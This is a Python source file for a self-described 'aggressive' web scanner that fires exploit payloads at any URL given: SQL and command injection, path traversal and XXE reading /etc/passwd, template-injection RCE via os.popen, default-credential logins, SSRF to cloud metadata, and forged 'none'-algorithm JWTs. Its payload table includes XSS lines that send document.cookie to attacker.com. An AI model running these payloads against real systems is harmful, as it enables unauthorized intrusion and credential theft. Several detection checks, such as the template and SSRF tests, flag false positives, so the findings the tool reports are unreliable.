#!/usr/bin/env python3
"""
AGGRESSIVE Web Vulnerability Scanner - Deep Penetration Testing
Focuses on exploitable vulnerabilities with proof-of-concept and payload testing
"""

import requests
import re
import json
import hashlib
import time
import urllib.parse
from urllib.parse import urlparse, urljoin, parse_qs, quote, unquote
from datetime import datetime
import sqlite3
import logging
from typing import Dict, List, Tuple, Optional
from concurrent.futures import ThreadPoolExecutor, as_completed
import warnings
import base64
import threading

warnings.filterwarnings('ignore', message='Unverified HTTPS request')
requests.packages.urllib3.disable_warnings()

logging.basicConfig(level=logging.INFO)
logger = logging.getLogger(__name__)

class ExploitVulnerabilityDB:
    """Aggressive vulnerability database with exploitation payloads"""
    
    def __init__(self, db_path='aggressive_vulns.db'):
        self.db_path = db_path
        self.init_db()
    
    def init_db(self):
        """Initialize with exploitable vulnerabilities"""
        conn = sqlite3.connect(self.db_path)
        c = conn.cursor()
        
        c.execute('''CREATE TABLE IF NOT EXISTS vulnerabilities
                     (id TEXT PRIMARY KEY, name TEXT, category TEXT, 
                      severity TEXT, cvss REAL, payloads TEXT, 
                      detection_method TEXT, exploitation TEXT)''')
        
        vulns = [
            # CRITICAL EXPLOITABLE (immediate RCE/Data Access)
            ("E001", "SQL Injection (Login Bypass)", "CRITICAL", "CRITICAL", 10.0, 
             "admin'--\nadmin' OR '1'='1\nadmin' UNION SELECT NULL,NULL--\nadmin' OR 1=1--",
             "Test parameter with quotes and SQL keywords", "Direct database access"),
            
            ("E002", "Command Injection (RCE)", "CRITICAL", "CRITICAL", 9.8,
             "; whoami\n| whoami\n& whoami\n`whoami`\n$(whoami)",
             "Test parameters in system commands", "Execute arbitrary system commands"),
            
            ("E003", "Path Traversal (File Read)", "CRITICAL", "CRITICAL", 9.5,
             "../../../../etc/passwd\n..\\..\\..\\windows\\win.ini\n....//....//....//etc/passwd",
             "Test file parameters with traversal", "Read sensitive system files"),
            
            ("E004", "XXE Injection (Data Exfiltration)", "CRITICAL", "CRITICAL", 9.3,
             '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>',
             "Test XML processing endpoints", "Extract files via entity expansion"),
            
            ("E005", "Remote Code Execution (Template)", "CRITICAL", "CRITICAL", 9.9,
             "{{7*7}}\n${7*7}\n<%= 7*7 %>\n{7*7}\n#{7*7}",
             "Test templating engines", "Execute arbitrary code in templates"),
            
            # HIGH EXPLOITABLE (Data Access/Auth Bypass)
            ("E006", "LDAP Injection", "HIGH", "HIGH", 8.8,
             "*\nadmin*\n*)(&(uid=*\nadmin)(|(uid=*",
             "Test LDAP bind parameters", "Bypass authentication or extract data"),
            
            ("E007", "NoSQL Injection", "HIGH", "HIGH", 8.6,
             '{"$ne":null}\n{"$gt":""}\n{"$regex":".*"}\n{$or:[{},{"a":"a"}]}',
             "Test MongoDB/NoSQL queries", "Bypass authentication or extract data"),
            
            ("E008", "SSRF (Internal Access)", "HIGH", "HIGH", 9.1,
             "http://localhost:8080\nhttp://127.0.0.1:22\nhttp://169.254.169.254/latest/meta-data/\nhttp://localhost/admin",
             "Test URL parameters", "Access internal services/metadata"),
            
            ("E009", "Insecure Deserialization", "HIGH", "HIGH", 8.1,
             "base64_encoded_serialized_object",
             "Test serialized object parameters", "Code execution through deserialization"),
            
            ("E010", "JWT Token Manipulation", "HIGH", "HIGH", 8.3,
             "eyJhbGciOiJub25lIn0.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwiaWF0IjoxNTE2MjM5MDIyfQ.",
             "Test JWT algorithm and signing", "Forge authentication tokens"),
            
            # EXPLOITABLE AUTHENTICATION
            ("E011", "Default Credentials", "HIGH", "HIGH", 8.5,
             "admin:admin\nadmin:password\nroot:root\nadmin:123456\nadmin:admin123",
             "Test common default accounts", "Direct authentication bypass"),
            
            ("E012", "Weak Authentication (Brute Force)", "HIGH", "HIGH", 8.2,
             "password.txt wordlist",
             "Test password endpoints without rate limiting", "Guess credentials"),
            
            ("E013", "Session Fixation", "HIGH", "HIGH", 7.5,
             "Set session ID before login, verify unchanged after",
             "Test session handling", "Hijack user sessions"),
            
            # EXPLOITABLE XSS
            ("E014", "Reflected XSS (Cookie Theft)", "HIGH", "HIGH", 7.1,
             '<img src=x onerror="fetch(\'http://attacker.com?cookie=\'+document.cookie)">',
             "Test input parameters reflected in HTML", "Steal user cookies/tokens"),
            
            ("E015", "Stored XSS (Persistent Attack)", "HIGH", "HIGH", 8.2,
             '<script>fetch("http://attacker.com?u="+document.cookie)</script>',
             "Test persistent user input", "Persistent credential theft"),
            
            ("E016", "DOM XSS", "HIGH", "HIGH", 7.1,
             '<img src=x onerror="alert(1)">',
             "Test client-side JavaScript handling", "Execute malicious code"),
            
            # EXPLOITABLE ACCESS CONTROL
            ("E017", "IDOR (Direct Resource Access)", "HIGH", "HIGH", 7.5,
             "Increment/modify ID parameters",
             "Test resource enumeration by ID", "Access unauthorized resources"),
            
            ("E018", "Privilege Escalation", "HIGH", "HIGH", 8.8,
             "Modify role/permission parameters",
             "Test authorization checks", "Gain administrative access"),
            
            ("E019", "Broken Function Access", "HIGH", "HIGH", 8.0,
             "Direct URL access to admin functions",
             "Test unauthorized function access", "Access restricted functions"),
            
            # EXPLOITABLE DATA EXPOSURE
            ("E020", "Sensitive Data in Response", "HIGH", "HIGH", 7.5,
             "API key, password, credit card in HTTP response",
             "Analyze HTTP responses", "Extract sensitive information"),
            
            ("E021", "Information Disclosure (Error)", "MEDIUM", "MEDIUM", 5.3,
             "Stack traces, SQL errors, file paths in errors",
             "Trigger application errors", "Extract system information"),
            
            ("E022", "Backup File Exposure", "MEDIUM", "MEDIUM", 6.5,
             ".bak, .backup, .old, .tmp, .sql, .zip",
             "Check for common backup extensions", "Access unprotected backups"),
            
            # EXPLOITABLE INJECTION VARIANTS
            ("E023", "OS Command Injection (Blind)", "HIGH", "HIGH", 9.0,
             "time 5; sleep 5",
             "Test time-based blind command injection", "Confirm RCE capability"),
            
            ("E024", "SQL Injection (Blind Time-based)", "HIGH", "HIGH", 8.6,
             "' AND SLEEP(5)-- -\n' OR SLEEP(5)-- -",
             "Test sleep/time delays", "Extract data from blind SQL injection"),
            
            ("E025", "SQL Injection (UNION-based)", "HIGH", "HIGH", 8.6,
             "' UNION SELECT NULL,database(),NULL-- -",
             "Test column enumeration", "Extract data directly"),
            
            # EXPLOITABLE CRYPTO/AUTH
            ("E026", "Weak Password Reset", "HIGH", "HIGH", 8.0,
             "Predictable tokens, no rate limiting",
             "Test password reset tokens", "Unauthorized account access"),
            
            ("E027", "Insecure API Key Storage", "HIGH", "HIGH", 8.3,
             "API keys in localStorage, cookies, request body",
             "Check for exposed credentials", "Account takeover"),
            
            ("E028", "CSRF (State Changing Action)", "MEDIUM", "MEDIUM", 6.5,
             '<img src="http://target/change-password?newpass=hacked">',
             "Test state-changing actions without tokens", "Perform unauthorized actions"),
            
            # FILE UPLOAD EXPLOITATION
            ("E029", "Arbitrary File Upload (RCE)", "CRITICAL", "CRITICAL", 9.3,
             "shell.php, shell.jsp, shell.aspx, reverse.elf",
             "Upload executable files", "Remote code execution"),
            
            ("E030", "File Upload (Zip Slip)", "HIGH", "HIGH", 8.1,
             "../../../etc/passwd in zip archive",
             "Extract archive with path traversal", "Write files outside directory"),
            
            # ADVANCED EXPLOITATION
            ("E031", "Server-Side Template Injection (RCE)", "CRITICAL", "CRITICAL", 9.3,
             "{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}",
             "Test template engines", "Direct code execution"),
            
            ("E032", "Logic Bomb Detection", "MEDIUM", "MEDIUM", 7.0,
             "Test negative amounts, zero prices, invalid dates",
             "Test business logic flaws", "Unauthorized transactions"),
            
            # WEAK POINTS
            ("E033", "Hardcoded Credentials (Source)", "CRITICAL", "CRITICAL", 9.2,
             "password=, api_key=, secret=, token=",
             "Search HTML/JavaScript source", "Direct credential access"),
            
            ("E034", "API Endpoint Without Auth", "HIGH", "HIGH", 8.5,
             "Direct API access without token verification",
             "Test endpoints without auth headers", "Unauthorized data access"),
            
            ("E035", "Rate Limit Bypass", "MEDIUM", "MEDIUM", 7.0,
             "X-Forwarded-For, X-Original-IP headers",
             "Bypass rate limiting", "Brute force attacks"),
            
            # EXPLOITATION VARIANTS
            ("E036", "SQLi in Cookie/Header", "HIGH", "HIGH", 8.4,
             "Inject SQL in cookies and headers",
             "Test all input sources", "Database compromise"),
            
            ("E037", "XXE (Billion Laughs)", "HIGH", "HIGH", 8.0,
             "XML entity expansion for DoS",
             "Test entity expansion limits", "Denial of service"),
            
            ("E038", "CORS Misconfiguration", "MEDIUM", "MEDIUM", 7.5,
             "Access-Control-Allow-Origin: * with credentials",
             "Test CORS headers", "Cross-origin data theft"),
            
            ("E039", "WebSocket Authentication Bypass", "HIGH", "HIGH", 8.0,
             "WebSocket without authentication checks",
             "Test WebSocket connections", "Unauthorized data access"),
            
            ("E040", "GraphQL Injection/Enumeration", "HIGH", "HIGH", 8.0,
             "__schema introspection, field enumeration",
             "Query GraphQL schema", "API enumeration and exploitation"),
        ]
        
        for vuln in vulns:
            try:
                c.execute("INSERT OR REPLACE INTO vulnerabilities VALUES (?, ?, ?, ?, ?, ?, ?, ?)", vuln)
            except Exception as e:
                logger.error(f"Error inserting vuln: {e}")
        
        conn.commit()
        conn.close()
    
    def get_vulnerability(self, vuln_id):
        """Get vulnerability with payloads"""
        conn = sqlite3.connect(self.db_path)
        c = conn.cursor()
        c.execute("SELECT * FROM vulnerabilities WHERE id = ?", (vuln_id,))
        result = c.fetchone()
        conn.close()
        return result

class AggressiveScanner:
    """Aggressive exploitation-focused vulnerability scanner"""
    
    def __init__(self, target_url: str, timeout: int = 15):
        self.target_url = target_url.rstrip('/')
        self.timeout = timeout
        self.vulndb = ExploitVulnerabilityDB()
        self.headers = {
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        }
        self.findings = []
        self.session = requests.Session()
        self.session.verify = False
        self.lock = threading.Lock()
    
    def add_finding(self, vuln_id: str, url: str, payload: str, evidence: str, exploitation: str):
        """Add vulnerable finding"""
        vuln_info = self.vulndb.get_vulnerability(vuln_id)
        if vuln_info:
            with self.lock:
                self.findings.append({
                    'id': vuln_id,
                    'name': vuln_info[1],
                    'category': vuln_info[2],
                    'severity': vuln_info[3],
                    'cvss': vuln_info[4],
                    'payload_used': payload,
                    'exploitation': exploitation,
                    'description': vuln_info[6],
                    'evidence': evidence,
                    'url': url,
                    'timestamp': datetime.now().isoformat(),
                    'exploitable': True
                })
    
    def extract_parameters(self) -> Dict[str, List[str]]:
        """Aggressively extract all parameters"""
        params = {}
        try:
            response = self.session.get(self.target_url, timeout=self.timeout)
            
            # Extract from GET parameters
            parsed = urlparse(self.target_url)
            if parsed.query:
                params['get'] = list(parse_qs(parsed.query).keys())
            
            # Extract from forms
            form_pattern = r'<input[^>]*name=["\']?([^"\'\s>]+)'
            forms = re.findall(form_pattern, response.text)
            params['post'] = forms
            
            # Extract from JavaScript
            js_pattern = r'(?:ajax|fetch|post|get)\(["\']([^"\']+)["\']'
            js_endpoints = re.findall(js_pattern, response.text)
            params['api'] = list(set(js_endpoints))
            
            # Extract from hidden fields
            hidden_pattern = r'<input[^>]*type=["\']?hidden["\']?[^>]*name=["\']?([^"\'\s>]+)'
            hidden = re.findall(hidden_pattern, response.text)
            params['hidden'] = hidden
            
            return params
        except:
            return {}
    
    def test_sql_injection(self):
        """Aggressive SQL injection testing"""
        payloads = [
            ("' OR '1'='1", "Boolean-based"),
            ("admin'--", "Comment-based"),
            ("' UNION SELECT NULL,database(),NULL--", "UNION-based"),
            ("' AND SLEEP(5)--", "Time-based"),
            ("') OR ('1'='1", "Parenthesis bypass"),
        ]
        
        params = self.extract_parameters()
        
        for param_type, param_list in params.items():
            for param in param_list[:5]:  # Limit to 5 per type
                for payload, ptype in payloads:
                    try:
                        test_url = f"{self.target_url}?{param}={quote(payload)}"
                        response = self.session.get(test_url, timeout=self.timeout)
                        
                        # Check for SQL errors or unusual responses
                        if any(indicator in response.text.lower() for indicator in 
                               ['sql', 'syntax', 'database', 'error', 'warning']):
                            self.add_finding("E001", test_url, payload, 
                                           f"SQL error detected: {ptype}", 
                                           "Login bypass, data extraction")
                        
                        # Check for time-based response
                        if 'SLEEP' in payload:
                            start = time.time()
                            self.session.get(test_url, timeout=10)
                            elapsed = time.time() - start
                            if elapsed > 3:
                                self.add_finding("E024", test_url, payload,
                                               f"Time delay detected: {elapsed:.2f}s",
                                               "Blind SQL injection confirmed")
                    except:
                        pass
    
    def test_command_injection(self):
        """Aggressive command injection testing"""
        payloads = [
            "; whoami #",
            "| whoami",
            "& whoami",
            "`whoami`",
            "$(whoami)",
            "; sleep 5 #",
        ]
        
        params = self.extract_parameters()
        
        for param_type, param_list in params.items():
            for param in param_list[:3]:
                for payload in payloads:
                    try:
                        test_url = f"{self.target_url}?{param}={quote(payload)}"
                        
                        start = time.time()
                        response = self.session.get(test_url, timeout=self.timeout)
                        elapsed = time.time() - start
                        
                        # Time-based detection
                        if 'sleep' in payload.lower() and elapsed > 3:
                            self.add_finding("E023", test_url, payload,
                                           f"Time delay: {elapsed:.2f}s",
                                           "Blind command injection confirmed")
                        
                        # Response-based detection
                        if any(x in response.text for x in ['root', 'uid=', 'gid=', 'groups=']):
                            self.add_finding("E002", test_url, payload,
                                           "Command output detected",
                                           "RCE - Execute arbitrary commands")
                    except:
                        pass
    
    def test_path_traversal(self):
        """Aggressive path traversal testing"""
        payloads = [
            "../../../../etc/passwd",
            "..\\..\\..\\windows\\win.ini",
            "....//....//....//etc/passwd",
            "..%252f..%252fetc%252fpasswd",
        ]
        
        traversal_endpoints = [
            f"{self.target_url}/file",
            f"{self.target_url}/download",
            f"{self.target_url}/view",
            f"{self.target_url}/read",
            f"{self.target_url}/path",
        ]
        
        for endpoint in traversal_endpoints:
            for payload in payloads:
                try:
                    test_url = f"{endpoint}?file={quote(payload)}"
                    response = self.session.get(test_url, timeout=self.timeout)
                    
                    if any(x in response.text for x in ['root:', 'Administrator', 'etc/passwd']):
                        self.add_finding("E003", test_url, payload,
                                       "Sensitive file content retrieved",
                                       "Read arbitrary system files")
                except:
                    pass
    
    def test_xxe_injection(self):
        """XXE exploitation testing"""
        xxe_payload = '''<?xml version="1.0"?><!DOCTYPE foo [
<!ENTITY xxe SYSTEM "file:///etc/passwd">
]><root>&xxe;</root>'''
        
        try:
            endpoints = [f"{self.target_url}/upload", f"{self.target_url}/import", f"{self.target_url}/parse"]
            
            for endpoint in endpoints:
                try:
                    response = self.session.post(endpoint, data=xxe_payload, 
                                                headers={'Content-Type': 'application/xml'},
                                                timeout=self.timeout)
                    
                    if 'root:' in response.text or 'etc/passwd' in response.text:
                        self.add_finding("E004", endpoint, xxe_payload,
                                       "File content in response",
                                       "XXE - Extract any file from server")
                except:
                    pass
        except:
            pass
    
    def test_rce_templates(self):
        """Template injection RCE testing"""
        payloads = [
            ("{{7*7}}", "Jinja2"),
            ("${7*7}", "Freemarker"),
            ("<%= 7*7 %>", "JSP"),
            ("#{7*7}", "Thymeleaf"),
        ]
        
        params = self.extract_parameters()
        
        for param_type, param_list in params.items():
            for param in param_list[:3]:
                for payload, engine in payloads:
                    try:
                        test_url = f"{self.target_url}?{param}={quote(payload)}"
                        response = self.session.get(test_url, timeout=self.timeout)
                        
                        # Check if expression was evaluated
                        if '49' in response.text or '7*7' not in response.text:
                            self.add_finding("E031", test_url, payload,
                                           f"Template evaluation detected ({engine})",
                                           "RCE via template injection")
                    except:
                        pass
    
    def test_default_credentials(self):
        """Test for default credentials"""
        creds = [
            ("admin", "admin"),
            ("admin", "password"),
            ("root", "root"),
            ("admin", "123456"),
            ("admin", "admin123"),
        ]
        
        login_urls = [
            f"{self.target_url}/login",
            f"{self.target_url}/admin",
            f"{self.target_url}/admin/login",
        ]
        
        for url in login_urls:
            for username, password in creds:
                try:
                    response = self.session.post(url, 
                                               data={'username': username, 'password': password},
                                               timeout=self.timeout)
                    
                    # Check for success indicators
                    if any(x in response.text.lower() for x in ['dashboard', 'welcome', 'logout', 'profile']):
                        self.add_finding("E011", url, f"{username}:{password}",
                                       "Login successful",
                                       "Direct authentication bypass")
                except:
                    pass
    
    def test_ssrf(self):
        """SSRF exploitation testing"""
        payloads = [
            "http://localhost:8080",
            "http://127.0.0.1:22",
            "http://169.254.169.254/latest/meta-data/",
            "http://localhost/admin",
        ]
        
        params = self.extract_parameters()
        
        for param_type, param_list in params.items():
            for param in param_list[:2]:
                for payload in payloads:
                    try:
                        test_url = f"{self.target_url}?{param}={quote(payload)}"
                        response = self.session.get(test_url, timeout=self.timeout)
                        
                        # Check for internal service responses
                        if len(response.text) > 100:
                            self.add_finding("E008", test_url, payload,
                                           f"Response received: {len(response.text)} bytes",
                                           "Access internal services/cloud metadata")
                    except:
                        pass
    
    def test_jwt_issues(self):
        """JWT manipulation testing"""
        try:
            # Check for JWT in cookies
            response = self.session.get(self.target_url)
            cookies = response.cookies
            
            for cookie_name, cookie_value in cookies.items():
                if self.is_jwt_like(cookie_value):
                    # Try 'none' algorithm
                    header = base64.urlsafe_b64encode(b'{"alg":"none"}').decode().rstrip('=')
                    payload = base64.urlsafe_b64encode(b'{"exp":9999999999}').decode().rstrip('=')
                    forged_jwt = f"{header}.{payload}."
                    
                    cookies[cookie_name] = forged_jwt
                    response = self.session.get(self.target_url, cookies=cookies)
                    
                    if 'dashboard' in response.text or 'admin' in response.text:
                        self.add_finding("E010", self.target_url, forged_jwt,
                                       "JWT validation bypassed",
                                       "Forge authentication tokens")
        except:
            pass
    
    def is_jwt_like(self, token):
        """Check if string looks like JWT"""
        return isinstance(token, str) and token.count('.') == 2
    
    def test_xss_payloads(self):
        """Advanced XSS testing"""
        payloads = [
            ('<img src=x onerror="alert(1)">', "Image event"),
            ('<svg onload="alert(1)">', "SVG onload"),
            ('"><script>alert(1)</script>', "Script injection"),
            ('javascript:alert(1)', "Protocol handler"),
        ]
        
        params = self.extract_parameters()
        
        for param_type, param_list in params.items():
            for param in param_list[:3]:
                for payload, xss_type in payloads:
                    try:
                        test_url = f"{self.target_url}?{param}={quote(payload)}"
                        response = self.session.get(test_url, timeout=self.timeout)
                        
                        if payload in response.text:
                            self.add_finding("E014", test_url, payload,
                                           f"Payload reflected in response ({xss_type})",
                                           "Steal user cookies/session tokens")
                    except:
                        pass
    
    def test_idor(self):
        """IDOR vulnerability testing"""
        # Test ID enumeration
        id_endpoints = [
            f"{self.target_url}/user/1",
            f"{self.target_url}/product/1",
            f"{self.target_url}/document/1",
            f"{self.target_url}/api/user/1",
        ]
        
        for endpoint in id_endpoints:
            responses = []
            for i in range(1, 4):
                try:
                    modified_url = endpoint.rsplit('/', 1)[0] + f"/{i}"
                    response = self.session.get(modified_url, timeout=self.timeout)
                    responses.append((i, response.status_code, len(response.text)))
                except:
                    pass
            
            # Check for enumeration
            if len(set(r[1] for r in responses)) > 1 and responses[1][1] == 200:
                self.add_finding("E017", endpoint, "ID enumeration",
                               "Different responses for different IDs",
                               "Access unauthorized resources")
    
    def run_aggressive_scan(self, max_workers=8) -> List[Dict]:
        """Run all aggressive exploitation tests"""
        scan_methods = [
            self.test_sql_injection,
            self.test_command_injection,
            self.test_path_traversal,
            self.test_xxe_injection,
            self.test_rce_templates,
            self.test_default_credentials,
            self.test_ssrf,
            self.test_jwt_issues,
            self.test_xss_payloads,
            self.test_idor,
        ]
        
        logger.info(f"Starting aggressive scan on {self.target_url}")
        
        with ThreadPoolExecutor(max_workers=max_workers) as executor:
            futures = [executor.submit(method) for method in scan_methods]
            for future in as_completed(futures):
                try:
                    future.result()
                except Exception as e:
                    logger.error(f"Scan error: {e}")
        
        return self.findings
    
    def get_report(self) -> Dict:
        """Generate detailed exploitation report"""
        # Sort by CVSS (exploitability)
        sorted_findings = sorted(self.findings, key=lambda x: x['cvss'], reverse=True)
        
        return {
            'target': self.target_url,
            'scan_date': datetime.now().isoformat(),
            'total_vulnerabilities': len(self.findings),
            'critical': len([v for v in self.findings if v['severity'] == 'CRITICAL']),
            'high': len([v for v in self.findings if v['severity'] == 'HIGH']),
            'medium': len([v for v in self.findings if v['severity'] == 'MEDIUM']),
            'exploitable': len([v for v in self.findings if v.get('exploitable')]),
            'avg_cvss': sum(v['cvss'] for v in self.findings) / len(self.findings) if self.findings else 0,
            'findings': sorted_findings,
            'high_priority': [v for v in sorted_findings if v['severity'] == 'CRITICAL'],
        }

if __name__ == "__main__":
    import sys
    if len(sys.argv) > 1:
        target = sys.argv[1]
        print(f"[*] Starting AGGRESSIVE scan on {target}...")
        scanner = AggressiveScanner(target)
        findings = scanner.run_aggressive_scan()
        report = scanner.get_report()
        print(json.dumps(report, indent=2))
